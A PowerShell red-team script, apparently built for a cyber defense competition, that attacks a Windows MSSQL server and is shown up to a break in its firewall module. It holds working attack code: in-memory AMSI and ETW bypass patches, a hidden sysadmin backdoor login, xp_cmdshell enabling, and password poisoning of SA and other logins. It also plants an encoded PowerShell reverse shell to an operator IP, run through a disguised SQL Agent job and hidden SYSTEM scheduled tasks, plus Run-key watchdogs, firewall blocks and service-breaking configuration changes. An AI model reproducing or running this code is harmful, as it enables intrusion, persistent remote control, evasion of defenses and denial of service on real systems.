# ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\
# CCDC Windows -- MSSQL Box Disruption + Persistence
# ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\
#
# 6-module script targeting the MSSQL scoring box.
# Disrupts MSSQL, RDP, and SMB scored service checks while planting
# SQL-native persistence for continued access.
#
# MODULES (canonical execution order):
#   1  SqlPoison   T1098.001           Credential poisoning + backdoor sysadmin + xp_cmdshell
#   2  SqlConfig   T1562               Port move to $SqlNewPort + Browser disable + Windows-only auth
#   3  SqlAgent    T1053.002           SQL Agent job reverse shell (every 15 min)
#   4  PortFence   T1562.004           Inbound firewall blocks 1433/3389/445 + watchdog
#   5  SvcSmash    T1489               Belt-and-suspenders: RDP disable + SMB hardening + watchdogs
#   6  MssqlShift  T1070               Anti-forensics cleanup [ALWAYS LAST]
#
# EXECUTION ORDER MATTERS:
#   Run SqlPoison BEFORE SqlConfig -- create backdoor while SQL is accessible,
#   then change port and restart. PortFence and SvcSmash can run at any time.
#   MssqlShift ALWAYS last.
#
# USAGE:
#   Interactive menu:     .\CCDC_Windows_MSSQL_DISRUPT.ps1
#   Run specific:         .\CCDC_Windows_MSSQL_DISRUPT.ps1 -Modules SqlPoison,PortFence
#   Run all in order:     .\CCDC_Windows_MSSQL_DISRUPT.ps1 -All
#   Status:               .\CCDC_Windows_MSSQL_DISRUPT.ps1 -Status
#   Skip already-done:    .\CCDC_Windows_MSSQL_DISRUPT.ps1 -All -Resume
#
# OPERATOR CONFIG: Set $RedTeamIP, $RedTeamPort, $SqlNewPort before running.
#
# REQUIREMENTS: PowerShell 5.1+, Administrator, Windows Server 2016/2019/2022
# ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\

#Requires -RunAsAdministrator
#Requires -Version 5.1

[CmdletBinding()]
param(
    [string[]] $Modules = @(),
    [switch]   $All,
    [switch]   $Status,
    [switch]   $Resume,
    [switch]   $Force
)

$ErrorActionPreference = "Continue"

# =============================================================================
# BOOTSTRAP -- AMSI + ETW IN-MEMORY PATCH
# =============================================================================

try {
    Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class MssqlMemPatch {
    [DllImport("kernel32")] public static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32")] public static extern IntPtr LoadLibrary(string n);
    [DllImport("kernel32")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint p, out uint o);
}
'@ -Language CSharp -ErrorAction Stop

    $amsiLib = [MssqlMemPatch]::LoadLibrary("amsi.dll")
    if ($amsiLib -ne [IntPtr]::Zero) {
        $amsiAddr = [MssqlMemPatch]::GetProcAddress($amsiLib, "AmsiScanBuffer")
        if ($amsiAddr -ne [IntPtr]::Zero) {
            [byte[]] $patch = 0x31, 0xC0, 0xC3
            $old = 0u
            $null = [MssqlMemPatch]::VirtualProtect($amsiAddr, [UIntPtr]3, 0x40, [ref]$old)
            $m = [System.Runtime.InteropServices.Marshal]
            for ($i = 0; $i -lt $patch.Length; $i++) { $m::WriteByte($amsiAddr, $i, $patch[$i]) }
            $null = [MssqlMemPatch]::VirtualProtect($amsiAddr, [UIntPtr]3, $old, [ref]$old)
        }
    }
    $ntdllLib = [MssqlMemPatch]::LoadLibrary("ntdll.dll")
    if ($ntdllLib -ne [IntPtr]::Zero) {
        $etwAddr = [MssqlMemPatch]::GetProcAddress($ntdllLib, "EtwEventWrite")
        if ($etwAddr -ne [IntPtr]::Zero) {
            [byte[]] $etwPatch = 0xC3
            $old = 0u
            $null = [MssqlMemPatch]::VirtualProtect($etwAddr, [UIntPtr]1, 0x40, [ref]$old)
            [System.Runtime.InteropServices.Marshal]::WriteByte($etwAddr, 0, $etwPatch[0])
            $null = [MssqlMemPatch]::VirtualProtect($etwAddr, [UIntPtr]1, $old, [ref]$old)
        }
    }
} catch { Write-Warning "Bootstrap patch failed: $_ -- continuing" }

# =============================================================================
#region OPERATOR CONFIG -- set ALL values before running
# =============================================================================

$RedTeamIP   = "172.31.40.6"
$RedTeamPort = 4455
$SqlNewPort  = 51433   # SQL Server is moved here; scoring checks on 1433 die

#endregion

# =============================================================================
# STATE FILE  (hidden CSV, matches P5 pattern)
# =============================================================================

$script:StateDir  = "C:\Windows\System32\spool\drivers\color"
$script:StateFile = "$($script:StateDir)\.mssql_state.csv"

function Read-StateFile {
    $tbl = @{}
    if (Test-Path $script:StateFile) {
        try {
            Import-Csv $script:StateFile -ErrorAction Stop | ForEach-Object {
                $tbl[$_.Module] = $_
            }
        } catch {}
    }
    return $tbl
}

function Write-StateFile {
    param([hashtable]$State)
    try {
        if (-not (Test-Path $script:StateDir)) {
            New-Item -ItemType Directory -Path $script:StateDir -Force | Out-Null
        }
        $State.Values | Sort-Object Module |
            Export-Csv $script:StateFile -NoTypeInformation -Force -ErrorAction Stop
        $f = Get-Item $script:StateFile -Force -ErrorAction SilentlyContinue
        if ($f) { $f.Attributes = 'Hidden,System' }
    } catch {}
}

function Set-ModuleState {
    param([string]$Module, [string]$Status, [string]$Notes = '')
    $state = Read-StateFile
    $state[$Module] = [PSCustomObject]@{
        Module    = $Module
        Status    = $Status
        Timestamp = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
        Notes     = $Notes
    }
    Write-StateFile $state
}

# =============================================================================
# COLOR HELPERS
# =============================================================================

function Write-Info    { param($m) Write-Host "[*] $m" -ForegroundColor Cyan    }
function Write-Success { param($m) Write-Host "[+] $m" -ForegroundColor Green   }
function Write-Warn    { param($m) Write-Host "[!] $m" -ForegroundColor Yellow  }
function Write-Err     { param($m) Write-Host "[-] $m" -ForegroundColor Red     }
function Write-Section { param($m) Write-Host "`n====[ $m ]====" -ForegroundColor Magenta }

# =============================================================================
# SQL HELPER FUNCTIONS
# =============================================================================

function _Get-SqlInstanceKey {
    # Returns registry key fragment like "MSSQL15.MSSQLSERVER" for the first found instance.
    $p = 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL'
    if (-not (Test-Path $p)) { return $null }
    $props = Get-ItemProperty -Path $p -ErrorAction SilentlyContinue
    if (-not $props) { return $null }
    $val = $props.MSSQLSERVER
    if ($val) { return $val }
    # Named instance fallback
    foreach ($prop in ($props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' })) {
        return $prop.Value
    }
    return $null
}

function _Get-SqlInstanceName {
    # Returns instance name like "MSSQLSERVER" or named instance
    $p = 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL'
    if (-not (Test-Path $p)) { return 'MSSQLSERVER' }
    $props = Get-ItemProperty -Path $p -ErrorAction SilentlyContinue
    if (-not $props) { return 'MSSQLSERVER' }
    if ($props.MSSQLSERVER) { return 'MSSQLSERVER' }
    foreach ($prop in ($props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' })) {
        return $prop.Name
    }
    return 'MSSQLSERVER'
}

function _Get-SqlConnString {
    param([string]$InstanceName = 'MSSQLSERVER')
    if ($InstanceName -eq 'MSSQLSERVER') {
        return "Server=localhost;Database=master;Integrated Security=SSPI;Connect Timeout=10;"
    }
    return "Server=localhost\$InstanceName;Database=master;Integrated Security=SSPI;Connect Timeout=10;"
}

function _Invoke-SQL {
    param(
        [string] $ConnString,
        [string] $Query,
        [switch] $NonQuery
    )
    try {
        $conn = New-Object System.Data.SqlClient.SqlConnection($ConnString)
        $conn.Open()
        $cmd = New-Object System.Data.SqlClient.SqlCommand($Query, $conn)
        $cmd.CommandTimeout = 30

        if ($NonQuery) {
            $rows = $cmd.ExecuteNonQuery()
            $conn.Close()
            return $rows
        }

        $reader  = $cmd.ExecuteReader()
        $results = [System.Collections.Generic.List[hashtable]]::new()
        while ($reader.Read()) {
            $row = @{}
            for ($i = 0; $i -lt $reader.FieldCount; $i++) {
                $row[$reader.GetName($i)] = $reader.GetValue($i)
            }
            $results.Add($row)
        }
        $reader.Close()
        $conn.Close()
        return $results
    } catch {
        Write-Err "SQL execution failed: $_"
        return $null
    }
}

function _New-RandomPassword {
    $rng = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
    $buf = [byte[]]::new(12)
    $rng.GetBytes($buf)
    return "Zx1!" + [System.Convert]::ToBase64String($buf)
}

function _Get-ShellPayload {
    $shell = @"
`$ip='$RedTeamIP';`$port=$RedTeamPort
try {
    `$c=New-Object System.Net.Sockets.TCPClient(`$ip,`$port)
    `$s=`$c.GetStream()
    [byte[]]`$b=0..65535|ForEach-Object{0}
    while((`$i=`$s.Read(`$b,0,`$b.Length)) -ne 0){
        `$d=([System.Text.Encoding]::ASCII).GetString(`$b,0,`$i)
        `$r=([System.Management.Automation.ScriptBlock]::Create(`$d).Invoke()|Out-String)
        `$e=[System.Text.Encoding]::ASCII.GetBytes(`$r)
        `$s.Write(`$e,0,`$e.Length)
        `$s.Flush()
    }
    `$c.Close()
} catch {}
"@
    return [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shell))
}

# =============================================================================
# MODULE 1 -- SqlPoison  (T1098.001 / T1505.001)
# SQL credential poisoning + hidden sysadmin backdoor + xp_cmdshell enable
# Run BEFORE SqlConfig (which restarts SQL Server).
# =============================================================================

function Invoke-SqlPoison {
    Write-Section "SqlPoison -- T1098.001 Credential Poisoning + Backdoor Sysadmin"

    $instanceName = _Get-SqlInstanceName
    $connStr      = _Get-SqlConnString -InstanceName $instanceName
    $script:SqlConnStr    = $connStr
    $script:SqlSvcName    = if ($instanceName -eq 'MSSQLSERVER') { 'MSSQLSERVER' } else { "MSSQL`$$instanceName" }
    $script:SqlNeedRestore = $false

    Write-Info "SQL instance: $instanceName  |  Service: $($script:SqlSvcName)"

    # -- Connectivity test: Windows Integrated Auth as local admin -----------
    Write-Info "Testing SQL connection via Windows Integrated Auth..."
    $testResult = _Invoke-SQL -ConnString $connStr -Query "SELECT @@VERSION AS V"

    if (-not $testResult) {
        # Fallback: single-user mode grants local admins sysadmin regardless of configuration
        Write-Warn "Direct connection failed -- attempting single-user mode bypass..."
        try {
            $svc      = Get-WmiObject Win32_Service -Filter "Name='$($script:SqlSvcName)'" -ErrorAction Stop
            $origPath = $svc.PathName
            $script:SqlOrigPath = $origPath

            Write-Info "Stopping SQL Server for single-user mode..."
            Stop-Service -Name $script:SqlSvcName -Force -ErrorAction Stop
            Start-Sleep 4

            # Append -m to service binary path
            $cleanPath = $origPath.TrimEnd()
            & sc.exe config $script:SqlSvcName binpath= "$cleanPath -m" | Out-Null
            Start-Service -Name $script:SqlSvcName -ErrorAction Stop
            Start-Sleep 6

            $testResult = _Invoke-SQL -ConnString $connStr -Query "SELECT @@VERSION AS V"
            if (-not $testResult) {
                Write-Err "Single-user mode connection also failed -- SqlPoison aborted"
                # Restore before returning
                & sc.exe config $script:SqlSvcName binpath= $origPath | Out-Null
                Stop-Service -Name $script:SqlSvcName -Force -ErrorAction SilentlyContinue
                Start-Sleep 3
                Start-Service -Name $script:SqlSvcName -ErrorAction SilentlyContinue
                return
            }
            Write-Success "Single-user mode connection established"
            $script:SqlNeedRestore = $true
        } catch {
            Write-Err "Single-user mode bypass failed: $_ -- SqlPoison aborted"
            return
        }
    } else {
        Write-Success "SQL Server connection established"
    }

    # -- Generate backdoor credentials ---------------------------------------
    $rng    = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
    $buf    = [byte[]]::new(8)
    $rng.GetBytes($buf)
    $suffix       = ([BitConverter]::ToString($buf)).Replace('-', '').ToLower().Substring(0, 8)
    $backLogin    = "svc_dbmon$suffix"
    $backPassword = _New-RandomPassword
    $script:SqlBackdoorLogin    = $backLogin
    $script:SqlBackdoorPassword = $backPassword

    # -- Create hidden sysadmin login ----------------------------------------
    Write-Info "Creating backdoor sysadmin login: $backLogin"
    $createLoginSQL = @"
IF NOT EXISTS (SELECT 1 FROM sys.server_principals WHERE name = N'$backLogin')
BEGIN
    CREATE LOGIN [$backLogin] WITH PASSWORD = N'$backPassword', CHECK_POLICY = OFF, CHECK_EXPIRATION = OFF;
END
EXEC master..sp_addsrvrolemember @loginame = N'$backLogin', @rolename = N'sysadmin';
"@
    $r = _Invoke-SQL -ConnString $connStr -Query $createLoginSQL -NonQuery
    if ($r -ne $null) {
        Write-Success "Backdoor sysadmin created: $backLogin"
        Write-Success "Backdoor password: $backPassword"
    } else {
        Write-Err "Backdoor login creation failed"
    }

    # -- Enable xp_cmdshell --------------------------------------------------
    Write-Info "Enabling xp_cmdshell..."
    $xpSQL = @"
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
"@
    _Invoke-SQL -ConnString $connStr -Query $xpSQL -NonQuery | Out-Null
    Write-Success "xp_cmdshell enabled"

    # -- Enable and poison SA ------------------------------------------------
    Write-Info "Poisoning SA account..."
    $saPass = _New-RandomPassword
    $saSQL  = @"
ALTER LOGIN [sa] ENABLE;
ALTER LOGIN [sa] WITH PASSWORD = N'$saPass', CHECK_POLICY = OFF;
"@
    $r = _Invoke-SQL -ConnString $connStr -Query $saSQL -NonQuery
    if ($r -ne $null) {
        Write-Success "SA password randomized -- scoring checks using SA will fail"
    }

    # -- Enumerate and randomize all other SQL logins ------------------------
    Write-Info "Enumerating SQL logins to poison..."
    $loginList = _Invoke-SQL -ConnString $connStr -Query @"
SELECT name FROM sys.server_principals
WHERE type_desc = 'SQL_LOGIN'
  AND is_disabled = 0
  AND name NOT IN (
      N'$backLogin',
      N'##MS_PolicyTsqlExecutionLogin##',
      N'##MS_PolicyEventProcessingLogin##',
      N'##MS_AgentSigningCertificate##'
  )
"@

    $poisonedCount = 0
    if ($loginList) {
        foreach ($row in $loginList) {
            $loginName = $row['name']
            $newPass   = _New-RandomPassword
            $r = _Invoke-SQL -ConnString $connStr `
                -Query "ALTER LOGIN [$loginName] WITH PASSWORD = N'$newPass', CHECK_POLICY = OFF;" `
                -NonQuery
            if ($r -ne $null) {
                $poisonedCount++
                Write-Info "Poisoned: $loginName"
            }
        }
        Write-Success "Poisoned $poisonedCount SQL logins"
    } else {
        Write-Warn "No additional SQL logins found to poison"
    }

    # -- Restore service path if single-user mode was used ------------------
    if ($script:SqlNeedRestore) {
        Write-Info "Restoring service path and restarting SQL Server normally..."
        try {
            & sc.exe config $script:SqlSvcName binpath= $script:SqlOrigPath | Out-Null
            Stop-Service -Name $script:SqlSvcName -Force -ErrorAction SilentlyContinue
            Start-Sleep 4
            Start-Service -Name $script:SqlSvcName -ErrorAction SilentlyContinue
            Start-Sleep 4
            Write-Success "SQL Server restored to multi-user mode"
            $script:SqlNeedRestore = $false
        } catch {
            Write-Err "Service restore failed: $_ -- manual check needed"
        }
    }

    # Persist creds to state for retrieval
    Set-ModuleState -Module 'SqlPoison' -Status 'SUCCESS' -Notes "$backLogin`:$backPassword"

    Write-Success "SqlPoison complete"
    Write-Warn "BACKDOOR: $backLogin  PASS: $backPassword"
    Write-Info "Verify: sqlcmd -S $env:COMPUTERNAME -U $backLogin -P `"$backPassword`" -Q `"EXEC xp_cmdshell 'whoami'`""
}

# =============================================================================
# MODULE 2 -- SqlConfig  (T1562)
# Move SQL Server TCP port away from 1433 + disable Browser + Windows-only auth
# Requires SQL Server restart to take effect -- done at end of module.
# =============================================================================

function Invoke-SqlConfig {
    Write-Section "SqlConfig -- T1562 SQL Server Port Change + Auth Mode Switch"

    $instanceKey  = _Get-SqlInstanceKey
    $instanceName = _Get-SqlInstanceName
    $svcName      = if ($instanceName -eq 'MSSQLSERVER') { 'MSSQLSERVER' } else { "MSSQL`$$instanceName" }

    if (-not $instanceKey) {
        Write-Err "Cannot detect SQL Server instance key -- SqlConfig aborted"
        return
    }

    Write-Info "Instance key: $instanceKey  |  New port: $SqlNewPort"

    # -- Change TCP port in registry ----------------------------------------
    # IPAll settings override per-interface settings.
    $tcpBasePath = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instanceKey\MSSQLServer\SuperSocketNetLib\Tcp"
    $tcpAllPath  = "$tcpBasePath\IPAll"

    if (Test-Path $tcpAllPath) {
        try {
            # Clear dynamic port assignment, set fixed port to $SqlNewPort
            Set-ItemProperty -Path $tcpAllPath -Name 'TcpPort'        -Value "$SqlNewPort" -Type String -Force
            Set-ItemProperty -Path $tcpAllPath -Name 'TcpDynamicPorts' -Value ''           -Type String -Force
            Write-Success "IPAll TCP port set to $SqlNewPort (was 1433)"
        } catch {
            Write-Err "Port change failed: $_"
        }
    } else {
        Write-Warn "TCP config path not found: $tcpAllPath -- port change skipped"
    }

    # Also disable TCP on port 1433 for each numbered IP entry
    if (Test-Path $tcpBasePath) {
        try {
            Get-ChildItem -Path $tcpBasePath -ErrorAction SilentlyContinue |
                Where-Object { $_.PSChildName -match '^IP\d+$' } |
                ForEach-Object {
                    Set-ItemProperty -Path $_.PSPath -Name 'TcpPort'         -Value ''      -Type String -Force -ErrorAction SilentlyContinue
                    Set-ItemProperty -Path $_.PSPath -Name 'TcpDynamicPorts' -Value '0'     -Type String -Force -ErrorAction SilentlyContinue
                    Set-ItemProperty -Path $_.PSPath -Name 'Enabled'         -Value '0'     -Type String -Force -ErrorAction SilentlyContinue
                }
            Write-Success "Per-IP TCP entries disabled"
        } catch {}
    }

    # -- Switch auth mode to Windows-only ------------------------------------
    # LoginMode 1 = Windows only; 2 = Mixed (SQL + Windows).
    # Switching to 1 kills all SQL login auth checks (scoring uses SQL auth).
    $loginModePath = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instanceKey\MSSQLServer"
    try {
        Set-ItemProperty -Path $loginModePath -Name 'LoginMode' -Value 1 -Type DWord -Force
        Write-Success "Auth mode switched to Windows-only (LoginMode=1) -- SQL logins blocked after restart"
    } catch {
        Write-Err "LoginMode change failed: $_"
    }

    # -- Disable SQL Server Browser service ---------------------------------
    # Browser enables named-instance discovery on UDP 1434; disabling it also
    # breaks some clients from finding the instance even if they know the name.
    try {
        $browserSvc = Get-Service -Name 'SQLBrowser' -ErrorAction SilentlyContinue
        if ($browserSvc) {
            Stop-Service -Name 'SQLBrowser' -Force -ErrorAction SilentlyContinue
            Set-Service  -Name 'SQLBrowser' -StartupType Disabled -ErrorAction SilentlyContinue
            # Belt-and-suspenders via registry
            Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\SQLBrowser' `
                -Name 'Start' -Value 4 -Type DWord -Force
            Write-Success "SQL Server Browser stopped and disabled"
        } else {
            Write-Info "SQLBrowser not present -- skipping"
        }
    } catch {
        Write-Err "SQLBrowser disable failed: $_"
    }

    # -- Restart SQL Server to apply port and auth mode changes -------------
    Write-Info "Restarting SQL Server service to apply changes ($svcName)..."
    try {
        Stop-Service -Name $svcName -Force -ErrorAction Stop
        Start-Sleep 5
        Start-Service -Name $svcName -ErrorAction Stop
        Start-Sleep 5
        Write-Success "SQL Server restarted -- now listening on port $SqlNewPort only"
        Write-Warn "Scoring check on port 1433 will now FAIL"
        Write-Warn "SQL login auth (SA and all poisoned accounts) will also FAIL (Windows-only mode)"
        Write-Info "Backdoor access: sqlcmd -S $env:COMPUTERNAME,$SqlNewPort -U $($script:SqlBackdoorLogin) -P `"<pass>`""
    } catch {
        Write-Err "SQL Server restart failed: $_ -- changes may not be active yet"
    }

    # -- Watchdog: re-applies port and auth mode if blue team reverts --------
    Write-Info "Installing SqlConfig watchdog Run key..."
    $watchPayload = @"
`$ik = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL' -ErrorAction SilentlyContinue).MSSQLSERVER
if (`$ik) {
    `$tp = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\`$ik\MSSQLServer\SuperSocketNetLib\Tcp\IPAll"
    `$lp = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\`$ik\MSSQLServer"
    if (Test-Path `$tp) {
        `$cur = (Get-ItemProperty `$tp -ErrorAction SilentlyContinue).TcpPort
        if (`$cur -ne '$SqlNewPort') {
            Set-ItemProperty -Path `$tp -Name 'TcpPort' -Value '$SqlNewPort' -Type String -Force
            Set-ItemProperty -Path `$tp -Name 'TcpDynamicPorts' -Value '' -Type String -Force
            Set-ItemProperty -Path `$lp -Name 'LoginMode' -Value 1 -Type DWord -Force
            Restart-Service 'MSSQLSERVER' -Force -ErrorAction SilentlyContinue
        }
    }
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'SqlDiagnosticHelper' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "SqlConfig watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "SqlConfig complete"
    Write-Info "Port: 1433 -> $SqlNewPort  |  Auth: Windows-only  |  Browser: disabled"
}

# =============================================================================
# MODULE 3 -- SqlAgent  (T1053.002)
# SQL Server Agent job reverse shell -- every 15 minutes, runs as Agent svc acct
# =============================================================================

function Invoke-SqlAgent {
    Write-Section "SqlAgent -- T1053.002 SQL Agent Job Reverse Shell"

    # Prefer backdoor login if SqlPoison ran; fall back to Windows Integrated Auth
    $connStr = $script:SqlConnStr
    if (-not $connStr) {
        $instanceName = _Get-SqlInstanceName
        $connStr      = _Get-SqlConnString -InstanceName $instanceName
    }

    # Try to reconnect using backdoor SQL login if available
    if ($script:SqlBackdoorLogin -and $script:SqlBackdoorPassword) {
        $instanceName = _Get-SqlInstanceName
        $svr = if ($instanceName -eq 'MSSQLSERVER') { 'localhost' } else { "localhost\$instanceName" }
        $connStr = "Server=$svr,$SqlNewPort;Database=master;User Id=$($script:SqlBackdoorLogin);Password=$($script:SqlBackdoorPassword);Connect Timeout=10;"
        $testResult = _Invoke-SQL -ConnString $connStr -Query "SELECT 1 AS OK"
        if (-not $testResult) {
            # Fall back to Windows auth (may still work pre-restart or if SqlConfig hasn't run)
            $connStr = _Get-SqlConnString -InstanceName $instanceName
        }
    }

    # -- Ensure SQL Server Agent is running ---------------------------------
    $agentSvcName = 'SQLSERVERAGENT'
    $agentSvc = Get-Service -Name $agentSvcName -ErrorAction SilentlyContinue
    if (-not $agentSvc) {
        Write-Warn "SQL Server Agent service not found -- SqlAgent requires SQLSERVERAGENT"
        Write-Warn "Installing fallback companion scheduled task instead..."
        $encoded = _Get-ShellPayload
        $action  = New-ScheduledTaskAction -Execute 'powershell.exe' `
            -Argument "-NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"
        $trigger = New-ScheduledTaskTrigger -RepetitionInterval ([timespan]::FromMinutes(15)) `
            -Once -At (Get-Date).AddSeconds(10)
        $settings = New-ScheduledTaskSettingsSet -Hidden -ExecutionTimeLimit ([timespan]::Zero) `
            -MultipleInstances IgnoreNew
        $principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' `
            -LogonType ServiceAccount -RunLevel Highest
        Register-ScheduledTask -TaskName 'SqlDiagMonitor' `
            -TaskPath '\Microsoft\Windows\TaskScheduler\' `
            -Action $action -Trigger $trigger -Settings $settings `
            -Principal $principal -Force -ErrorAction SilentlyContinue | Out-Null
        Write-Success "Fallback scheduled task registered (every 15 min)"
        return
    }

    if ($agentSvc.Status -ne 'Running') {
        Write-Info "Starting SQL Server Agent..."
        try {
            Set-Service -Name $agentSvcName -StartupType Automatic -ErrorAction SilentlyContinue
            Start-Service -Name $agentSvcName -ErrorAction Stop
            Start-Sleep 4
            Write-Success "SQL Server Agent started"
        } catch {
            Write-Warn "Could not start SQL Server Agent: $_ -- falling back to scheduled task"
            $encoded = _Get-ShellPayload
            $action  = New-ScheduledTaskAction -Execute 'powershell.exe' `
                -Argument "-NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"
            $trigger = New-ScheduledTaskTrigger -RepetitionInterval ([timespan]::FromMinutes(15)) `
                -Once -At (Get-Date).AddSeconds(10)
            $settings = New-ScheduledTaskSettingsSet -Hidden -ExecutionTimeLimit ([timespan]::Zero) `
                -MultipleInstances IgnoreNew
            $principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' `
                -LogonType ServiceAccount -RunLevel Highest
            Register-ScheduledTask -TaskName 'SqlDiagMonitor' `
                -TaskPath '\Microsoft\Windows\TaskScheduler\' `
                -Action $action -Trigger $trigger -Settings $settings `
                -Principal $principal -Force | Out-Null
            Write-Success "Fallback scheduled task registered"
            return
        }
    } else {
        Write-Success "SQL Server Agent already running"
    }

    # -- Create the agent job ------------------------------------------------
    Write-Info "Installing SQL Agent reverse shell job..."
    $encoded = _Get-ShellPayload

    # Escape single quotes in the base64 string for embedding in T-SQL string literals
    # Base64 never contains single quotes so this is a no-op; kept for correctness.
    $jobName    = 'Database Health Statistics'
    $stepCmd    = "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"

    $agentJobSQL = @"
USE msdb;
IF EXISTS (SELECT 1 FROM msdb.dbo.sysjobs WHERE name = N'$jobName')
    EXEC msdb.dbo.sp_delete_job @job_name = N'$jobName', @delete_unused_schedule = 1;

EXEC msdb.dbo.sp_add_job
    @job_name = N'$jobName',
    @enabled = 1,
    @description = N'Collects and aggregates database health metrics for reporting.';

EXEC msdb.dbo.sp_add_jobstep
    @job_name    = N'$jobName',
    @step_name   = N'Collect Metrics',
    @step_id     = 1,
    @subsystem   = N'CmdExec',
    @command     = N'$stepCmd',
    @on_success_action = 1,
    @on_fail_action    = 1;

EXEC msdb.dbo.sp_add_jobschedule
    @job_name             = N'$jobName',
    @name                 = N'Every15Min',
    @freq_type            = 4,
    @freq_interval        = 1,
    @freq_subday_type     = 4,
    @freq_subday_interval = 15,
    @active_start_time    = 0;

EXEC msdb.dbo.sp_add_jobserver
    @job_name    = N'$jobName',
    @server_name = N'(local)';
"@

    $r = _Invoke-SQL -ConnString $connStr -Query $agentJobSQL -NonQuery
    if ($r -ne $null) {
        Write-Success "SQL Agent job created: '$jobName' (every 15 min via CmdExec subsystem)"
        Write-Info "Job runs as: SQL Server Agent service account (usually NT Service\\SQLSERVERAGENT or SYSTEM)"
    } else {
        Write-Err "SQL Agent job creation failed"
        Write-Warn "If SQL Server restarted to new port and Windows-only auth, re-run SqlAgent AFTER SqlConfig"
    }

    # -- Also install companion scheduled task (belt and suspenders) --------
    Write-Info "Installing companion scheduled task as redundant persistence..."
    try {
        $action  = New-ScheduledTaskAction -Execute 'powershell.exe' `
            -Argument "-NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"
        $trigger = New-ScheduledTaskTrigger -RepetitionInterval ([timespan]::FromMinutes(20)) `
            -Once -At (Get-Date).AddSeconds(30)
        $settings = New-ScheduledTaskSettingsSet -Hidden -ExecutionTimeLimit ([timespan]::Zero) `
            -MultipleInstances IgnoreNew
        $principal = New-ScheduledTaskPrincipal -UserId 'NT AUTHORITY\SYSTEM' `
            -LogonType ServiceAccount -RunLevel Highest
        Register-ScheduledTask -TaskName 'SqlPerfCollector' `
            -TaskPath '\Microsoft\Windows\TaskScheduler\' `
            -Action $action -Trigger $trigger -Settings $settings `
            -Principal $principal -Force | Out-Null
        Write-Success "Companion task registered: SqlPerfCollector (every 20 min)"
    } catch {
        Write-Err "Companion task failed: $_"
    }

    Write-Success "SqlAgent complete"
    Write-Info "Persistence: SQL Agent job '$jobName' + scheduled task SqlPerfCollector"
}

# =============================================================================
# MODULE 4 -- PortFence  (T1562.004)
# Inbound firewall blocks for 1433/3389/445 + watchdog to re-apply if removed
# Our reverse shell is OUTBOUND so inbound blocks don't affect our access.
# =============================================================================

function Invoke-PortFence {
    Write-Section "PortFence -- T1562.004 Firewall Block Rules for Scored Ports"

    $rulesToCreate = @(
        @{ Name = 'Block-MSSQL-Inbound'; Port = 1433; Proto = 'TCP'; Note = 'MSSQL scoring check'  }
        @{ Name = 'Block-RDP-Inbound';   Port = 3389; Proto = 'TCP'; Note = 'RDP scoring check'    }
        @{ Name = 'Block-SMB-Inbound';   Port = 445;  Proto = 'TCP'; Note = 'SMB scoring check'    }
        @{ Name = 'Block-SMB-UDP';       Port = 445;  Proto = 'UDP'; Note = 'SMB NetBIOS over UDP'  }
        @{ Name = 'Block-SQL-UDP-1434';  Port = 1434; Proto = 'UDP'; Note = 'SQL Browser discovery' }
    )

    foreach ($r in $rulesToCreate) {
        # Remove any existing rule with the same name first
        Remove-NetFirewallRule -DisplayName $r.Name -ErrorAction SilentlyContinue

        try {
            New-NetFirewallRule `
                -DisplayName  $r.Name `
                -Direction    Inbound `
                -Protocol     $r.Proto `
                -LocalPort    $r.Port `
                -Action       Block `
                -Profile      Any `
                -Enabled      True `
                -ErrorAction  Stop | Out-Null
            Write-Success "Block rule created: $($r.Name) ($($r.Proto)/$($r.Port)) -- $($r.Note)"
        } catch {
            Write-Err "Rule creation failed for $($r.Name): $_"
        }
    }

    # -- Also remove any existing allow rules for these ports ---------------
    # Windows Firewall default allows for RDP and SMB may exist and must be disabled.
    Write-Info "Disabling existing allow rules for 3389, 445, 1433..."
    @('3389', '445', '1433') | ForEach-Object {
        $port = $_
        Get-NetFirewallPortFilter -Protocol TCP -LocalPort $port -ErrorAction SilentlyContinue |
            Get-NetFirewallRule -ErrorAction SilentlyContinue |
            Where-Object { $_.Action -eq 'Allow' -and $_.Direction -eq 'Inbound' } |
            ForEach-Object {
                try {
                    Disable-NetFirewallRule -Name $_.Name -ErrorAction Stop
                    Write-Success "Disabled allow rule: $($_.DisplayName)"
                } catch {}
            }
    }

    # -- Allow outbound to $RedTeamIP (our C2 -- belt and suspenders) -------
